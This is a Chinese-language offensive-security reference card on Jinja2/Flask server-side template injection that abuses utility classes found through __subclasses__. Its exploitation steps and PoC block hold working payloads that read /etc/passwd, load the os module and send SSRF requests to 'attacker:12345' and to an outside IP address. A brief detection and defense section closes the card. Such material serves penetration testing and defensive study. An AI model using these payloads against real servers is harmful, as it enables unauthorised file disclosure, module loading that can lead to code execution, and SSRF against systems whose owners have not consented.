---
id: web-python-ssti-jinja2-subclass-utility-gadgets
title: Jinja2 SSTI 子类枚举工具类 gadget：LazyFile/FileLoader 读文件、ScriptInfo 取 Flask app、ImpImporter/BuiltinImporter 导入模块、HTTPConnection SSRF
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-subclass-utility-gadgets
aliases:
- Jinja2 LazyFile
- flask helpers _PackageBoundObject open_resource
- FileLoader get_data
- ScriptInfo load_app
- ImpImporter BuiltinImporter load_module
- HTTPConnection SSTI SSRF
tags:
- python
- jinja2
- flask
- ssti
- subclasses
- file-read
- ssrf
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V833
  verified_at: '2026-11-15T22:41:52+08:00'
  notes: 已对照原文（外链图片未下载）核对：LazyFile/[_PackageBoundObject.open_resource/FileLoader/ScriptInfo().load_app()/ImpImporter/BuiltinImporter/HTTPConnection 各 gadget 的类名、调用参数与原文一致；已修正 _PackageBoundObject 构造参数顺序为 (import_name, template_folder, root_path) 与 FileLoader.get_data(self, path) 签名（原文 get_data(0,path) 为 self 占位）；索引 91/288/335/409/428/430/80/228 仅对应 Python3.7.1/flaskapp 容器，卡内已强调按环境枚举；SignalDictMixin DoS 排除、module 误区说明合理；dedup_review 与 subclasses-index-rce 区分成立；未声明受影响版本；未本机复现。
---

## 一句话结论

在有 `__subclasses__` 访问权的 Jinja2 SSTI 里，除定位 `Popen` 执行命令外，还可按类名枚举出具备实用能力的类：`click.utils.LazyFile`、`flask.helpers._PackageBoundObject.open_resource`、`_frozen_importlib_external.FileLoader.get_data` 可读任意文件，`flask.cli.ScriptInfo().load_app()` 可取当前 Flask app（并调 `open_instance_resource` 做目录穿越读文件），`pkgutil.ImpImporter`/`_frozen_importlib.BuiltinImporter` 可导入模块，`http.client.HTTPConnection` 可发起 SSRF；索引需在目标环境枚举，不能硬编码。

## 原理

- `object.__subclasses__()` 返回解释器已加载的全部直接子类，其中包含 Flask/Werkzeug/click/importlib 等依赖中的工具类；这些类的构造器或类方法提供了文件、应用对象、导入与网络能力，等价于把 SSTI 的“表达式求值”扩展成信息收集/文件读取/SSRF 的面。
- 各 gadget 的能力来源：
  - `click.utils.LazyFile(path)` 构造时打开文件，`.read()` 读取内容；
  - `flask.helpers._PackageBoundObject(import_name, template_folder=None, root_path=None).open_resource(name)` 以 `os.path.join(root_path, name)` 拼接资源路径，`name` 用绝对路径或 `../` 可穿越读任意文件；
  - `_frozen_importlib_external.FileLoader.get_data(self, path)` 按路径读取字节；在类上直接调用时把 self 传占位 0（原文写法 `get_data(0, "/etc/passwd")`）；
  - `flask.cli.ScriptInfo().load_app()` 返回当前 Flask app，`app.open_instance_resource(name)` 存在目录穿越；
  - `pkgutil.ImpImporter(path).find_module(name).load_module(name)` / `_frozen_importlib.BuiltinImporter.load_module(name)` 可在模板中加载任意模块（拿到 `os` 等）；
  - `http.client.HTTPConnection(host:port).request(method, path)` 发起 HTTP 请求，形成 SSRF。
- 这些类在 `__subclasses__()` 中的下标随 Python 版本与已加载依赖变化（原文 Docker `jcdemo/flaskapp`、Python 3.7.1 环境里分别是 91/288/335/409/428/430/80/228），所以必须先枚举类名再取下标。
- 为什么成立：Jinja2 表达式可调用任意 Python 可调用对象；一旦能访问 `object.__subclasses__()`，Python 运行时的整个已加载类图都成为 gadget 池。

## 触发条件

- 存在未沙箱化（或沙箱未拦截 `__subclasses__`）的 Jinja2/Flask SSTI，能返回表达式结果。
- 目标进程已加载对应依赖：click、Flask、importlib 标准库、http.client（Flask 应用通常具备，但仍需枚举确认）。
- 注入长度允许子类枚举/长表达式；命令执行链不可用或被过滤时作为替代能力。

## 利用步骤

1. 枚举子类名与下标：
   `{% for c in [].__class__.__base__.__subclasses__() %}{{ loop.index0 }}:{{ c.__name__ }}{% endfor %}`，或 fuzz `{{[].__class__.__base__.__subclasses__()[§i§]}}` 导出类名。
2. 找可处理单个路径参数的类：fuzz `{{[].__class__.__base__.__subclasses__()[i]("/etc/passwd")}}`，观察报错/返回值。
3. 按类名使用对应 gadget（下标以目标实际为准）：
   - 文件读取：`{{[].__class__.__base__.__subclasses__()[409]("/etc/passwd").read()}}`
   - 应用资源穿越：`{{[].__class__.__base__.__subclasses__()[428]("fuck","/").open_resource("/etc/passwd").read()}}`
   - FileLoader：`{{[].__class__.__base__.__subclasses__()[91].get_data(0,"/etc/passwd")}}`
   - Flask app：`{{[].__class__.__base__.__subclasses__()[430]().load_app()}}`，再 `...load_app().open_instance_resource("/etc/passwd").read()`
   - 导入模块：`{{[].__class__.__base__.__subclasses__()[288]("/usr/local/lib/python3.7").find_module("os").load_module("os")}}` 或 `{{[].__class__.__base__.__subclasses__()[80].load_module("os")}}`
   - SSRF：`{{[].__class__.__base__.__subclasses__()[228]("attacker:12345").request("GET","/index.php")}}`
4. 若需要命令执行，优先用 `Popen`/`os._wrap_close` 子类索引（见关联卡）；工具类 gadget 适合只读文件或网络探测。

## PoC

```jinja2
{# 示例索引来自原文 Python 3.7.1 容器，实际必须重新枚举 #}
{{[].__class__.__base__.__subclasses__()[409]("/etc/passwd").read()}}
{{[].__class__.__base__.__subclasses__()[428]("fuck","/").open_resource("/etc/passwd").read()}}
{{[].__class__.__base__.__subclasses__()[91].get_data(0,"/etc/passwd")}}
{{[].__class__.__base__.__subclasses__()[430]().load_app().open_instance_resource("/etc/passwd").read()}}
{{[].__class__.__base__.__subclasses__()[288]("/usr/local/lib/python3.7").find_module("os").load_module("os")}}
{{[].__class__.__base__.__subclasses__()[80].load_module("os")}}
{{[].__class__.__base__.__subclasses__()[228]("87.94.119.19:12345").request("GET","/index.php")}}
```

原文还测试了 `decimal.SignalDictMixin` 可直接崩溃应用（DoS，未纳入本卡）以及 `module` 类不能用于加载任意模块的坑点。

## 变体与关联

- 关联：`web-python-ssti-jinja2-subclasses-index-rce`（同一 `__subclasses__` 枚举方法，目标是定位 Popen/os._wrap_close 执行命令）；`web-python-ssti-jinja2-template-limited-globals-undefined-self`（拿不到全局对象时的 `__globals__` 链）。
- 变体：`ScriptInfo().load_app()` 之后还能调用 app 的配置/路由/实例资源等接口；`HTTPConnection` 可换成 `urllib` 等已加载类做 SSRF。
- 边界：沙箱/白名单会拦截 `__subclasses__`；索引随环境漂移，硬编码必失败；DoS 类 gadget 按规则不收录。

## 检测与防御

- 检测：模板请求出现 `__subclasses__`、`LazyFile`、`open_resource`、`get_data`、`load_app`、`ImpImporter`、`BuiltinImporter`、`HTTPConnection` 等组合。
- 防御：不要渲染用户可控模板；使用 SandboxedEnvironment 并禁止 `__subclasses__`/危险类；限制 Web 进程出网与文件系统读权限；最小权限运行 Flask。
